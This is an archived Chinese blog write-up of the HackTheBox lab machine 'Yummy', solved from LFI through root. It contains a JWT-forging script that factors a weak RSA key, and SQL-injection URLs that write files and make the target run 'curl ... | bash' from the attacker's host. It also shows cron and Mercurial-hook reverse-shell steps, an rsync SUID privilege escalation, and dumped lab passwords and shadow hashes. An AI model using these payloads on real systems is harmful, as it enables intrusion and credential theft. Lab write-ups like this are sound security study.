---
title: Machine - Yummy
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2024/12/machine-yummy
published_at: '2024-12-01'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- HackTheBox
summary: Z3n1th blog
license: 版权归原作者所有
content_hash: sha256:0a0266e8d263981e4f2ecde168e47a57f8fa2fe16feb768e452710dab36e4496
---

> **原文标题**：Machine - Yummy
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2024/12/machine-yummy>
> **发布日期**：2024-12-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Yummy

## 0x1 nmap

```bash
nmap -A  -v -T5 10.129.3.237

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 a2:ed:65:77:e9:c4:2f:13:49:19:b0:b8:09:eb:56:36 (ECDSA)
|_  256 bc:df:25:35:5c:97:24:f2:69:b4:ce:60:17:50:3c:f0 (ED25519)
80/tcp open  http    Caddy httpd
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Caddy
|_http-title: Did not follow redirect to http://yummy.htb/
Aggressive OS guesses: Linux 3.1 (95%), Linux 3.2 (95%), AXIS 210A or 211 Network Camera (Linux 2.6.17) (95%), ASUS RT-N56U WAP (Linux 3.4) (93%), Linux 3.16 (93%), Linux 2.6.32 (93%), Linux 2.6.39 - 3.2 (93%), Linux 3.1 - 3.2 (93%), Linux 3.2 - 4.9 (93%), Linux 3.5 (93%)
No exact OS matches for host (test conditions non-ideal).
Uptime guess: 0.000 days (since Mon Oct  7 01:37:40 2024)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=260 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 8888/tcp)
HOP RTT       ADDRESS
1   131.53 ms 10.10.16.1
2   75.69 ms  10.129.3.237
```

## 0x2 Web-80

打开界面能看到下面的界面,用 wappalyzer 可以看到是 caddy 的 webserver

![image.png](./images/01.webp)

先随便注册一个账号进去,看到有个 `iCalendar Reminder` (尝试找以前的漏洞打但是不能成功)

![image.png](./images/02.webp)

在这里我们首先在 `BOOK A TABLE` 里面随机填写之后,返回 dashboard页面会显示 `SAVE ICALENDAR`,那我们在选择 `SAVE ICALENDAR` 时候抓包,这里点击完的第二个包在请求头直接改

![image.png](./images/03.webp)

![image.png](./images/04.webp)

能看到有 qa 和 dev 用户什么的,继续 lfi 看看有没有一些什么有趣的东西,因为前面看到了是 caddy 的服务器,网上搜索后尝试去 fuzz 路径去找一下配置文件(这里没啥有趣的东西)

```bash
/etc/caddy/Caddyfile
```

然后去 LFI 读取定时任务 `/etc/crontab`,把三个 sh 脚本都分别查看(这里在 LFI 成功一次后就需要重新打不然会显示 500)

![image.png](./images/05.webp)

```bash
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the `crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
# You can also override PATH, but by default, newer versions inherit it from the environment
#PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name command to be executed
17 *	* * *	root	cd / && run-parts --report /etc/cron.hourly
25 6	* * *	root	test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6	* * 7	root	test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6	1 * *	root	test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
#
*/1 * * * * www-data /bin/bash /data/scripts/app_backup.sh
*/15 * * * * mysql /bin/bash /data/scripts/table_cleanup.sh
* * * * * mysql /bin/bash /data/scripts/dbmonitor.sh
```

`/data/scripts/app_backup.sh`

```sh
#!/bin/bash

cd /var/www
/usr/bin/rm backupapp.zip
/usr/bin/zip -r backupapp.zip /opt/app
```

`/data/scripts/table_cleanup.sh`

```sh
#!/bin/sh

/usr/bin/mysql -h localhost -u chef yummy_db -p'3wDo7gSRZIwIHRxZ!' < /data/scripts/sqlappointments.sql
```

`/data/scripts/dbmonitor.sh`

```sh
#!/bin/bash

timestamp=$(/usr/bin/date)
service=mysql
response=$(/usr/bin/systemctl is-active mysql)

if [ "$response" != 'active' ]; then
    /usr/bin/echo "{\"status\": \"The database is down\", \"time\": \"$timestamp\"}" > /data/scripts/dbstatus.json
    /usr/bin/echo "$service is down, restarting!!!" | /usr/bin/mail -s "$service is down!!!" root
    latest_version=$(/usr/bin/ls -1 /data/scripts/fixer-v* 2>/dev/null | /usr/bin/sort -V | /usr/bin/tail -n 1)
    /bin/bash "$latest_version"
else
    if [ -f /data/scripts/dbstatus.json ]; then
        if grep -q "database is down" /data/scripts/dbstatus.json 2>/dev/null; then
            /usr/bin/echo "The database was down at $timestamp. Sending notification."
            /usr/bin/echo "$service was down at $timestamp but came back up." | /usr/bin/mail -s "$service was down!" root
            /usr/bin/rm -f /data/scripts/dbstatus.json
        else
            /usr/bin/rm -f /data/scripts/dbstatus.json
            /usr/bin/echo "The automation failed in some way, attempting to fix it."
            latest_version=$(/usr/bin/ls -1 /data/scripts/fixer-v* 2>/dev/null | /usr/bin/sort -V | /usr/bin/tail -n 1)
            /bin/bash "$latest_version"
        fi
    else
        /usr/bin/echo "Response is OK."
    fi
fi

[ -f dbstatus.json ] && /usr/bin/rm -f dbstatus.json
```

可以找到压缩包位置在 `/var/www/backupapp.zip`,下载下来看到了 signature.py

```python
#!/usr/bin/python3

from Crypto.PublicKey import RSA
from cryptography.hazmat.backends import default_backend
from cryptography.hazmat.primitives import serialization
import sympy

# Generate RSA key pair
q = sympy.randprime(2**19, 2**20)
n = sympy.randprime(2**1023, 2**1024) * q
e = 65537
p = n // q
phi_n = (p - 1) * (q - 1)
d = pow(e, -1, phi_n)
key_data = {'n': n, 'e': e, 'd': d, 'p': p, 'q': q}
key = RSA.construct((key_data['n'], key_data['e'], key_data['d'], key_data['p'], key_data['q']))
private_key_bytes = key.export_key()

private_key = serialization.load_pem_private_key(
    private_key_bytes,
    password=None,
    backend=default_backend()
)
public_key = private_key.public_key()
```

verify.py

```python
#!/usr/bin/python3

from flask import request, jsonify
import jwt
from config import signature

def verify_token():
    token = None
    if "Cookie" in request.headers:
        try:
            token = request.headers["Cookie"].split(" ")[0].split("X-AUTH-Token=")[1].replace(";", '')
        except:
            return jsonify(message="Authentication Token is missing"), 401

    if not token:
        return jsonify(message="Authentication Token is missing"), 401

    try:
        data = jwt.decode(token, signature.public_key, algorithms=["RS256"])
        current_role = data.get("role")
        email = data.get("email")
        if current_role is None or ("customer" not in current_role and "administrator" not in current_role):
            return jsonify(message="Invalid Authentication token"), 401

        return (email, current_role), 200

    except jwt.ExpiredSignatureError:
        return jsonify(message="Token has expired"), 401
    except jwt.InvalidTokenError:
        return jsonify(message="Invalid token"), 401
    except Exception as e:
        return jsonify(error=str(e)), 500
```

这里一看就是要对 cookie 进行伪造,解密可以查看发现是一个 RSA,代码里面也有(n 这么大可分解得到 p,q )

![image.png](./images/06.webp)

然后写一个脚本去伪造 admin 的 cookie,这里记住在改 cookie 的时候别把 `X-AUTH-Token` 带进来了

```python
import base64
import json
import jwt
from Crypto.PublicKey import RSA
from cryptography.hazmat.backends import default_backend
from cryptography.hazmat.primitives import serialization
import sympy

token = "eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJlbWFpbCI6IjFAMS5jb20iLCJyb2xlIjoiYWRtaW5pc3RyYXRvciIsImlhdCI6MTcyODQwNTkzOSwiZXhwIjoxNzI4NDA5NTM5LCJqd2siOnsia3R5IjoiUlNBIiwibiI6Ijg2MzcyMTM5MTk0NzcxMTE0MTc4MTA1NzM3MzY1MjU4OTgzMjI2OTQzNjU2MTMyNDQ4MDY0ODMyMTAzOTU5MDI5MDcyMDYzODM1MjQ5OTA4OTUzNjU1MDQ0NzYyMjA5Mjk4NDkyNzIxNTMyMDkyMzQ1NjkyMzU4NTQ3Mjc1NzAyNTIwMDU5MTQxNDIzOTc3MzE4NDMwNDI4NDY0MjczNDE1MTQ1NTYyNzI1Njk2OTc4MDM2NDU1MTExMjI3MDg2ODIyMTI1OTkxOTg2OTg3NTgyNDMwMDQzNjc3MTA2MDYwMTUxMTU1NDcyMDI3OTI4MzEwMDUwMDQ2MDg5NzMwODU1NDQxNjA1MjI3MTYxNDY0NjkxMTUzOTY0NzIzMzUyNzk2MjM0NjM0MjM5NDg3ODU0Mzg4Njg3MjkxIiwiZSI6NjU1Mzd9fQ.Atn5Te3bVALbFMMmxetUKpZcpjWhbKsUFq1zENJjgkMAQAGbPXmiAZ3q48YwAsik7owJ39CAJklSAgcI513vSdlG3cd_FlmQHwyxpg6sCVu4UIfAG9d0xFx9xgeXnCvR1nytJ7IQ-dewsUVewB0bbvoRtAJXRt2nk3yesGpIFuHvwJc"

def add_padding(b64_str):
    while len(b64_str) % 4 != 0:
        b64_str += '='
    return b64_str

def base64url_decode(input):
    input = add_padding(input)
    input = input.replace('-', '+').replace('_', '/')
    return base64.b64decode(input)

# Decode the payload
js = json.loads(base64url_decode(token.split(".")[1]).decode())
n = int(js["jwk"]['n'])
p, q = list((sympy.factorint(n)).keys())
e = 65537
phi_n = (p - 1) * (q - 1)
d = pow(e, -1, phi_n)
key_data = {'n': n, 'e': e, 'd': d, 'p': p, 'q': q}
key = RSA.construct((key_data['n'], key_data['e'], key_data['d'], key_data['p'], key_data['q']))
private_key_bytes = key.export_key()

private_key = serialization.load_pem_private_key(
    private_key_bytes,
    password=None,
    backend=default_backend()
)
public_key = private_key.public_key()

data = jwt.decode(token, public_key, algorithms=["RS256"])
data["role"] = "administrator"

new_token = jwt.encode(data, private_key, algorithm="RS256")
print(new_token)
```

伪造后替换 cookie 得到 admin 然后可以看到

![image.png](./images/07.webp)

然后之前源码里面的 app.py 里面有这个页面的源码(肯定有 sql 注入)

```python
@app.route('/admindashboard', methods=['GET', 'POST'])
def admindashboard():
        validation = validate_login()
        if validation != "administrator":
            return redirect(url_for('login'))

        try:
            connection = pymysql.connect(**db_config)
            with connection.cursor() as cursor:
                sql = "SELECT * from appointments"
                cursor.execute(sql)
                connection.commit()
                appointments = cursor.fetchall()

                search_query = request.args.get('s', '')

                # added option to order the reservations
                order_query = request.args.get('o', '')

                sql = f"SELECT * FROM appointments WHERE appointment_email LIKE %s order by appointment_date {order_query}"
                cursor.execute(sql, ('%' + search_query + '%',))
                connection.commit()
                appointments = cursor.fetchall()
            connection.close()

            return render_template('admindashboard.html', appointments=appointments)
        except Exception as e:
            flash(str(e), 'error')
            return render_template('admindashboard.html', appointments=appointments)
```

然后这里得结合前面的 `/data/scripts/dbmonitor.sh`,该脚本会检查是否存在 `dbstatus.json`,如果存在且不包含 `database is down`,那就会执行 `/bin/bash "$latest_version"`,其中 `latest_version=$(/usr/bin/ls -1 /data/scripts/fixer-v* 2>/dev/null | /usr/bin/sort -V | /usr/bin/tail -n 1)`,因此只需要在 `/data/scripts/dbstatus.json` 写入除了 `database is down` 的内容,然后再在 `/data/scripts/fixer-v____` 写入恶意命令就会执行 `/bin/bash /data/scripts/fixer-v____`,所以 payload 如下

```sql
http://yummy.htb/admindashboard?s=aa&o=ASC%3b++select+"ping%3b"+INTO+OUTFILE++'/data/scripts/dbstatus.json'+%3b
http://yummy.htb/admindashboard?s=aa&o=ASC%3b++select+"curl+10.10.16.38/1.sh+|bash%3b"+INTO+OUTFILE++'/data/scripts/fixer-v___'+%3b
```

## 0x3 Shell as mysql

![image.png](./images/08.webp)

想到之前的 crontab,那这里可以用 crontab 的定时任务提权,大致思路就是替换掉执行的脚本为反弹 shell 的就可以

```bash
mv /data/scripts/app_backup.sh /data/scripts/app_backup.sh.old
mv "1.sh" /data/scripts/app_backup.sh
```

## 0x4 Shell as www-data

![image.png](./images/09.webp)

然后在当前目录下查找隐藏目录, `/var/www/app-qatesting/.hg/store/data/app.py.i` 文件里面有账号密码可以用来 ssh

```bash
www-data@yummy:~/app-qatesting/.hg/store/data$ strings /var/www/app-qatesting/.hg/store/data/app.py.i | grep "user"
<app-qatesting/.hg/store/data/app.py.i | grep "user"
9    'user': 'chef',
6    'user': 'qa',

www-data@yummy:~/app-qatesting/.hg/store/data$ strings /var/www/app-qatesting/.hg/store/data/app.py.i | grep "pass"
<app-qatesting/.hg/store/data/app.py.i | grep "pass"
    'password': '3wDo7gSRZIwIHRxZ!',
    'password': 'jPAd!XQCtn8Oc@2B',

qa:jPAd!XQCtn8Oc@2B
```

## 0x5 Shell as qa

![image.png](./images/10.webp)

然后就能拿到 user,跑了个 sudo -l 能得到

```bash
qa@yummy:~$ sudo -l
[sudo] password for qa:
Matching Defaults entries for qa on localhost:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User qa may run the following commands on localhost:
    (dev : dev) /usr/bin/hg pull /home/dev/app-production/
```

这里也有 hg 文件,上面提权到这里也是在.hg 文件夹里面找到了,搜索后发现是 Mercurial 版本控制系统的源码泄露,搜索后发现 Mercurial 里面有一个 hook 操作可以添加恶意命令,然后在 hook 加上恶意文件的路径,在执行 sudo 的命令时候可以触发恶意代码,那我们需要先将配置文件复制到一个可以控制的路径,并在其中添加恶意代码

```bash
cd /tmp
wget http://10.10.16.38/1.sh -O revshell.sh
chmod +x /tmp/revshell.sh
mkdir .hg
chmod 777 .hg
cp ~/.hgrc .hg/hgrc
echo -e "\n[hooks]\npost-pull = /tmp/revshell.sh" >> /tmp/.hg/hgrc
```

## 0x6 Shell as dev

![image.png](./images/11.webp)

```bash
dev@yummy:/tmp$ sudo -l
sudo -l
Matching Defaults entries for dev on localhost:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User dev may run the following commands on localhost:
    (root : root) NOPASSWD: /usr/bin/rsync -a --exclude\=.hg /home/dev/app-production/* /opt/app/
```

rsync 这里会把文件夹归档的复制目录和权限, `--exclude=.hg`: 这个选项告诉 `rsync` 排除 `.hg` 目录。`.hg` 是 Mercurial（版本控制系统）相关的目录,里面包含版本控制信息,不需要同步。那其实就是直接/bin/bash 给复制过来到 `/home/dev/app-production` 目录然后再去增加 suid 权限,最后在使用 sudo 命令时顺便将获得 suid 权限的 bash 文件以 root 权限运行这样就能实现提权(下面的命令要么手速快点要么直接写&&连在一起就行)

```bash
cd /home/dev/
cp /bin/bash app-production/bash
chmod u+s app-production/bash
sudo /usr/bin/rsync -a --exclude=.hg /home/dev/app-production/* --chown root:root /opt/app/
/opt/app/bash -p
```

![image.png](./images/12.webp)

`dev-app-cleanup.sh`

```sh
#!/bin/bash

# Directory to delete and restore
APP_DIR="/home/dev/app-production"
ZIP_FILE="/root/scripts/yummy-dev-app.zip"

# Delete the /home/dev/app-production directory
if [ -d "$APP_DIR" ]; then
    /usr/bin/echo "Deleting the directory $APP_DIR"
    /usr/bin/rm -rf "$APP_DIR"
else
    /usr/bin/echo "$APP_DIR does not exist."
fi

/usr/bin/mkdir "$APP_DIR"
cd "$APP_DIR"
/usr/bin/unzip -o "$ZIP_FILE"
/usr/bin/chown -R dev:dev "$APP_DIR"
```

Hashes

```
root:$y$j9T$VFiopFqX2qPhPh4xaO0Gd/$t9kjP.3F4.0JsG5ZYe.e2vSY1A/71UzvQANY4SToQ98:19871:0:99999:7:::
daemon:*:19836:0:99999:7:::
bin:*:19836:0:99999:7:::
sys:*:19836:0:99999:7:::
sync:*:19836:0:99999:7:::
games:*:19836:0:99999:7:::
man:*:19836:0:99999:7:::
lp:*:19836:0:99999:7:::
mail:*:19836:0:99999:7:::
news:*:19836:0:99999:7:::
uucp:*:19836:0:99999:7:::
proxy:*:19836:0:99999:7:::
www-data:$y$j9T$S21blsbdDkEltq9K0dVWh.$xJ9DB6rlVtaqyy1Wr7ZNEQNyDpYqc9J.azcfx8u2f52:19871:0:99999:7:::
backup:*:19836:0:99999:7:::
list:*:19836:0:99999:7:::
irc:*:19836:0:99999:7:::
_apt:*:19836:0:99999:7:::
nobody:*:19836:0:99999:7:::
systemd-network:!*:19836::::::
systemd-timesync:!*:19836::::::
dhcpcd:!:19836::::::
messagebus:!:19836::::::
systemd-resolve:!*:19836::::::
pollinate:!:19836::::::
polkitd:!*:19836::::::
syslog:!:19836::::::
uuidd:!:19836::::::
tcpdump:!:19836::::::
tss:!:19836::::::
landscape:!:19836::::::
fwupd-refresh:!*:19836::::::
usbmux:!:19858::::::
sshd:!:19858::::::
dev:$y$j9T$1/WsUm7je9IFkzgVjqRjX0$kqpuG3yR.ax0.hzHJp5NL0G4943t/fcVU7LnDKitfv1:19871:0:99999:7:::
mysql:$y$j9T$G9DPvQTVigsYa1P8PJZXw.$b88UbsM554ljSq.SVHU6BEbL/9QCVJ1a78WZSxt4uk2:19871::::::
caddy:!:19860::::::
postfix:!:19866::::::
qa:$y$j9T$75Hb7WaRlgpORQQSzqUNS/$ZkK/Yb1QrMTAgHsd4qViPxTRDd4v6BaA2nrSyp0YAI3:19871:0:99999:7:::
_laurel:!:19996::::::
```
